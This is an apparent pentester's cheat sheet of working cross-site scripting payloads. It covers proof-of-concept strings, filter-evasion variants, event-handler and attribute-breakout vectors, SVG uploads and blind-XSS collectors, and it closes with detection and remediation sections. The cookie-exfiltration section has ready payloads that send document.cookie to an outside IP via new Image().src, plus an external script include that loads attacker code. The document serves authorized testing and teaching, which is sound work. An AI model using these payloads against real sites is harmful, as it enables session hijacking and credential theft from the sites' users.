# Generic XSS Payloads

A working set of cross-site scripting payloads ordered the way you actually use them — harmless proof-of-concept first, then filter evasion, then the impact demonstrations that turn a `alert(1)` into a reportable finding.

> [!warning] Authorized use only
> These payloads execute attacker-controlled JavaScript in another person's browser session. Use them only against applications you own or have written permission to test. Never plant a stored payload on a live multi-user site "just to check" — you will fire it at real users, and cookie-stealing payloads exfiltrate real credentials to a real host.

---

## Overview

Cross-site scripting exists when data you control reaches a page in a way that lets the browser parse it as script rather than as text. The payloads below are the concrete strings that demonstrate that, grouped by *what problem each group solves*:

| Group | Solves |
|---|---|
| Proof-of-concept | "Does script run at all here?" |
| Case and tag obfuscation | "The word `script` is being filtered." |
| Event-handler payloads | "`<script>` tags are stripped but other tags survive." |
| Attribute breakout | "My input lands inside an HTML attribute." |
| Cookie exfiltration | "It runs — now show the actual impact." |
| External script inclusion | "I need more than one line of JavaScript." |
| Out-of-band collectors | "The payload is stored and fires somewhere I cannot see." |

Reach for this note once [[Generic-Payloads]] has told you that `<` and `>` survive a round trip into the response body. For the vulnerability itself and its variants, see [[Cross-Site-Scripting(XSS)]]; for sink-side analysis of *why* a given page is vulnerable, [[XSS-Vulnerable-Code-Analysis]].

---

## How to Use

### 1. Find the reflection context before choosing a payload

The single most common reason a payload "does not work" is that it was written for the wrong context. Send a unique harmless marker such as `zqx931` first, find it in the response source, and read what surrounds it:

| Where your marker lands | What you need |
|---|---|
| HTML body text — `<p>zqx931</p>` | A plain tag: `<script>alert(1)</script>`, `<svg/onload=alert(1)>` |
| Inside a quoted attribute — `value="zqx931"` | Break out first: `"><svg/onload=alert(1)>` or stay in and add a handler: `" onmouseover=alert(1) x="` |
| Inside an unquoted attribute — `value=zqx931` | No quote needed: ` onmouseover=alert(1)` |
| Inside a `<script>` block — `var s = "zqx931";` | Close the string, not the tag: `";alert(1);//` |
| Inside a URL attribute — `href="zqx931"` | `javascript:alert(1)` |
| Inside an HTML comment — `<!-- zqx931 -->` | Close it: `--><svg/onload=alert(1)>` |
| Never appears in source but appears on screen | DOM-based — see [[DOM-Based-Cross-Site-Scripting]] |

### 2. Prove execution with the least intrusive thing that works

`alert(1)` is noisy and blocked by some hardened browser configurations. `alert(document.domain)` is strictly better: it proves execution *and* proves which origin the script runs in, which is the fact that matters in a report. `print()` and `confirm()` are alternatives when `alert` itself is blocked.

### 3. Escalate deliberately

Order of escalation, each step producing a stronger finding:

1. Execution proof — `alert(document.domain)`.
2. Session-context proof — `alert(document.cookie)` (shows the cookie is not `HttpOnly`).
3. Out-of-band proof — an image beacon to a host you control (shows exfiltration is possible).
4. Full payload — an external script (shows arbitrary capability).

Stop at the lowest step that satisfies the engagement's rules.

### 4. Encoding and WAF-evasion notes

- **URL-encode for transport.** `#` must be `%23` or it becomes a fragment and never reaches the server. `+` decodes to a space in a form body — use `%2B` for a literal plus. `&` inside a payload must be `%26` or it splits the parameter.
- **HTML entities do not execute.** If your `<` comes back as `&lt;` the sink is encoded and that reflection is not exploitable. Entity-encoding is only useful *inside* an attribute that the browser decodes before parsing, e.g. `href="javas&#99;ript:alert(1)"`.
- **Case is irrelevant to the parser.** `<Script>`, `<sCript>` and `<SCRIPT>` are identical to a browser and different to a naive case-sensitive filter — that is why the case-variant group exists.
- **Recursive stripping is a filter bug, not a filter.** A filter that removes the string `script` once turns `<sc<script>ript>` into `<script>`. Same trick with `<img` → `<im<img>g`.
- **Whitespace is flexible.** `<svg/onload=...>`, `<svg%09onload=...>`, `<svg%0aonload=...>` and `<svg onload=...>` all parse; `/` between the tag name and the attribute is legal HTML and defeats a filter looking for `svg `.
- **Quotes are often optional.** `<img src=x onerror=alert(1)>` needs no quotes at all, so a quote-stripping filter changes nothing.
- **Content Security Policy changes the answer.** If a CSP header is present, inline handlers and inline `<script>` may be blocked outright while an injected `<script src=...>` from an allowlisted origin still runs. See [[Content-Security-Policy-Bypass]].

---

## Proof-of-Concept Payloads

The first things to try. `document.domain` is preferred over a bare `1` because the popup itself tells you the origin.

```html
<script>alert(1)</script>
<script>alert(123);</script>
<script>alert("Armour");</script>
<script>alert(document.domain)</script>
<script>alert(document.cookie)</script>
```

---

## Case and Tag Obfuscation

For filters that match the literal lowercase string `script`, or that strip a blocked substring exactly once.

```html
<Script>alert(1)</Script>
<sCript>alert(document.domain)</sCript>
<sc<script>ript>alert(1)</sc</script>ript>
```

The third payload is the recursive-stripping bypass: a filter that deletes the inner `<script>` and `</script>` leaves behind `<script>alert(1)</script>`.

---

## Event-Handler Payloads

When `<script>` is stripped but other tags survive. These are the workhorses — `<svg/onload>` and `<img onerror>` in particular, because they are short, need no quotes, and fire without any user interaction.

```html
<img src="abc" onerror="alert(1)">
<img src="" onerror="alert(document.cookie)">
<img src='x' onerror='alert(document.cookie)' />
<svg/onload=alert(1)>
<BODY ONLOAD=alert('1')>
<marquee onstart=alert(1)></marquee>
<audio src/onerror=alert(1)>
<audio src/onerror=prompt(123)>
<audio src/onerror=confirm(123)>
<body onload=alert(123) >
<body onload=confirm(123) >
<body onload=prompt(123) >
```

Notes on the individual vectors:

- `<img onerror>` fires because the `src` is invalid — the failure *is* the trigger, so it needs no interaction and no valid image.
- `<svg/onload=...>` is the shortest reliable auto-firing payload at 21 characters; use it where input length is capped.
- `<body onload>` only fires if the injection point is early enough that a second `<body>` is parsed, so it fails in many contexts where `<svg>` succeeds.
- `<marquee onstart>` and `<audio onerror>` are useful specifically because older denylists enumerate `script`/`img`/`svg` and forget them.
- `prompt()` and `confirm()` substitute for `alert()` where `alert` is the filtered word or is suppressed by the browser.

---

## Attribute Breakout Payloads

For when your input lands inside a quoted HTML attribute. The leading `"` closes the attribute and the `>` closes the tag, putting you back in element context.

```html
"><script>alert(document.domain)</script>
"><script>alert(document.domain + '\n' + "1")</script>
"><script>alert(document.domain + '\n' + "Name")</script>
"<img src='x' onerror='alert(10)' />"
"><iframe src='https://testforiframe.site/'>
```

The `document.domain + '\n' + "..."` variants are a labelling trick: when you have injected the same payload into many parameters at once, the second string identifies *which* one fired. Replace the label with your parameter name.

If the attribute is single-quoted, swap the leading `"` for `'`. If it is unquoted, no breakout character is needed — a space is enough.

---

## Cookie and Session Exfiltration

This is the step that converts "a popup appeared" into a demonstrated session-hijacking impact. Each of these makes the victim's browser issue a request to a host you control, carrying `document.cookie` in the URL.

```html
<script>new Image().src="http://192.0.2.6/?c="+document.cookie;</script>
<script>var i=new Image; i.src="http://192.0.2.6/?"+document.cookie;</script>
```

> [!note]
> `192.0.2.6` is the lab collector address from the original course notes. **Replace it with your own listener** before use — as written these payloads send data to whatever now occupies that lab address.

Stand up the collector with anything that logs a request line:

```bash
# Minimal collector: prints the full request, including the cookie in the query string.
python3 -m http.server 80
```

```bash
# Or watch raw, which also shows headers and the Referer (the vulnerable URL).
nc -lvnp 80
```

What you will and will not capture:

- Cookies marked `HttpOnly` are **not** in `document.cookie` and will not appear. Their absence is itself a finding worth recording — it means the control is present and working.
- Cookies marked `Secure` are only sent to HTTPS origins, but `document.cookie` reads them regardless of your collector's scheme.
- Tokens in `localStorage` / `sessionStorage` are not cookies; read them explicitly with `localStorage.getItem('token')` if that is where the session lives.
- Where the demonstration must avoid touching real session material, exfiltrate `document.domain` and `location.href` only — it proves the same channel without handling credentials.

---

## External Script Inclusion

When the payload is longer than the input allows, or you want to iterate on the JavaScript without re-triggering the injection each time, load the real logic from a host you control.

```html
<script src="http://192.0.2.6/test.js" ></script>
```

Everything after this is ordinary JavaScript in `test.js`, running in the victim's origin — read the DOM, issue same-origin `fetch()` calls with the victim's cookies attached, submit forms, exfiltrate results. This is the payload to use when the finding needs to demonstrate a specific business impact (e.g. changing the victim's email address) rather than generic script execution.

Again: substitute your own host. Same-origin restrictions apply to the *page's* origin, not the script's, so a script loaded cross-origin still has full access to the including page.

---

## Out-of-Band Collectors for Blind XSS

When the payload is stored and rendered somewhere you cannot see — an admin panel, a support-ticket viewer, a log dashboard, an exported report — you need a payload that phones home from wherever it eventually fires.

```html
"><script src="https://ee.xss.ht/"></script>
```

This is an XSS Hunter Express-style collector: the injected script reports back the firing URL, the DOM, the cookies and the user agent, so you learn both *that* it fired and *where*. Point it at your own instance rather than at any public host — see [[XSSHunter-Express-Setup]] for standing one up, and [[Blind-XSS]] for the methodology and the places worth seeding.

Burp Collaborator serves the same purpose for a simple "did it fire" signal without the reporting UI.

---

## SVG and Hosted Proof-of-Concept Vectors

An SVG file is an XML document that the browser will execute script from when it is served as `image/svg+xml` and navigated to directly. This makes SVG upload a frequent stored-XSS vector on any site that accepts "images".

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
```

Save that as `poc.svg`, upload it, then open the resulting file URL directly. It only executes when the browser *navigates* to the file — an SVG referenced by `<img src="poc.svg">` does not run its script.

Two long-standing hosted proof-of-concept files referenced in the original notes, useful when you need a third-party URL rather than your own infrastructure:

```text
https://brutelogic.com.br/poc.svg
http://xss.rocks/scriptlet.html
```

> [!tip]
> Prefer your own host. Third-party PoC URLs can change content without warning, and pointing a client's browser at an external site you do not control is poor engagement hygiene.

---

## Local Test Harness

A standalone page for confirming that a payload's JavaScript is syntactically valid before you spend requests firing it at a target — and for demonstrating the three escalation steps side by side. Save as `xss.html` and open it locally.

```html
<!DOCTYPE html>
<html>
<head>
	<meta charset="utf-8">
	<meta name="viewport" content="width=device-width, initial-scale=1">
	<title>Test XSS</title>
	<script>
		alert("123");
		alert(document.domain);
		alert(document.cookie);
	</script>
</head>
<body>

</body>
</html>
```

Opened from `file://`, `document.domain` is empty and `document.cookie` is empty — that is expected. Serve it over HTTP (`python3 -m http.server`) to see realistic values.

---

## Adapting to a Target

- **Length limits.** `<svg/onload=alert(1)>` is 21 characters. If even that is too long, inject into two parameters that are concatenated in the output, or use a shortened external include.
- **Character bans.** No parentheses? ``<svg/onload=alert`1`>`` uses a tagged template literal as the call. No quotes? `<img src=x onerror=alert(document.domain)>` uses none.
- **Framework escaping.** React, Angular and modern template engines escape by default; the exploitable sinks are the explicit opt-outs (`dangerouslySetInnerHTML`, `v-html`, `bypassSecurityTrustHtml`, `|safe`). Look for those in the source rather than fuzzing blindly.
- **Stored vs reflected.** A stored payload fires for other people, so keep it inert (`alert(document.domain)` at most) until you have permission for a fuller demonstration, and always record where you planted it so it can be removed.
- **Mutation XSS.** Where a sanitiser runs client-side, payloads that are re-parsed after sanitisation (`<noscript><p title="</noscript><img src=x onerror=alert(1)>">`) can survive it. This is a distinct class worth a separate pass.

---

## Detection

What these payloads look like to a defender:

- **Angle brackets and handler names in stored fields.** `<script`, `onerror=`, `onload=`, `javascript:`, `<svg`, `<iframe` reaching a name, comment, address or ticket-body field. Log and alert on the submitted value, not just the outcome.
- **CSP violation reports.** A `report-uri` / `report-to` endpoint is the highest-fidelity XSS detector available, because it fires on *actual attempted execution* in a real browser rather than on a string match. `blocked-uri` pointing at an unknown external host, or `script-src-elem` violations with `inline` as the source, are near-conclusive.
- **Outbound requests from user browsers to unusual hosts.** The `new Image().src="http://.../?c="+document.cookie` pattern produces a GET to an unrelated domain whose query string contains a value shaped like a session cookie. Egress logs and DNS logs both catch this.
- **`Referer` leakage on the collector side is the mirror image** — the vulnerable page's URL is in the `Referer` header of the exfiltration request. If you are the defender, that same relationship means the victim's own proxy logs identify the vulnerable page for you.
- **Recursive-strip artefacts.** Seeing `<sc<script>ript>` in a request is proof the attacker has profiled your filter, which means your filter is the control — a reason to escalate the finding.
- **Blind XSS is detected in the admin plane.** Script execution inside an internal dashboard, at an internal-only URL, originating from a customer-supplied field, is a stored XSS reaching staff. Instrument admin interfaces with CSP reporting first; they are usually the least protected and the highest value.

---

## Remediation

The class fails when untrusted data can never be parsed as script. In priority order:

1. **Context-aware output encoding at every sink.** HTML body, HTML attribute, JavaScript string, URL and CSS each require a different encoder. Use the framework's auto-escaping template layer and never concatenate HTML by hand. This is the fix — every payload above becomes visible literal text.
2. **Do not use dangerous sinks.** `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout` with a string, `dangerouslySetInnerHTML`, `v-html`. Prefer `textContent` / `createElement` + `setAttribute`. Most real-world XSS in a modern codebase is one of these opt-outs.
3. **Sanitise HTML with a maintained library when rich text is genuinely required.** DOMPurify or an equivalent server-side allowlist parser. Never a regex, never a `str_replace` denylist — the obfuscation section above exists precisely because those fail.
4. **Deploy a strict Content Security Policy.** `script-src` with nonces or hashes and `'strict-dynamic'`, no `unsafe-inline`, no `unsafe-eval`, plus `object-src 'none'` and `base-uri 'none'`. CSP does not fix the bug but it converts most successful injections into a blocked, *reported* event.
5. **Set `HttpOnly` on session cookies**, plus `Secure` and `SameSite=Lax` or `Strict`. This directly defeats the `document.cookie` exfiltration payloads and limits what a successful injection is worth.
6. **Control file uploads.** Serve user-supplied files from a separate origin, with `Content-Type` forced to a safe value and `Content-Disposition: attachment`, and reject or rewrite SVG. This closes the `poc.svg` vector.
7. **Validate on input as defence in depth** — type, length, format — but never as the primary control. Input validation cannot know the output context, and the output context is what determines exploitability.

---

## References

- PortSwigger XSS cheat sheet — <https://portswigger.net/web-security/cross-site-scripting/cheat-sheet>
- PortSwigger Web Security Academy — Cross-site scripting — <https://portswigger.net/web-security/cross-site-scripting>
- payloadbox XSS payload list — <https://raw.githubusercontent.com/payloadbox/xss-payload-list/master/Intruder/xss-payload-list.txt>
- OWASP Cross Site Scripting Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP DOM based XSS Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>
- OWASP Content Security Policy Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html>
- DOMPurify — <https://github.com/cure53/DOMPurify>
- CWE-79: Improper Neutralization of Input During Web Page Generation — <https://cwe.mitre.org/data/definitions/79.html>

---

## Related
- [[Cross-Site-Scripting(XSS)]] — the parent technique, variants and methodology.
- [[DOM-Based-Cross-Site-Scripting]] — client-side sinks where the payload never reaches the server.
- [[Blind-XSS]] — methodology for payloads that fire out of sight.
- [[XSSHunter-Express-Setup]] — standing up your own out-of-band XSS collector.
- [[XSS-Vulnerable-Code-Analysis]] — reading the source to find which sink is exploitable.
- [[Content-Security-Policy-Bypass]] — what to do when CSP blocks the payloads above.
- [[Generic-Payloads]] — metacharacter probes for confirming a reflection before choosing a payload.
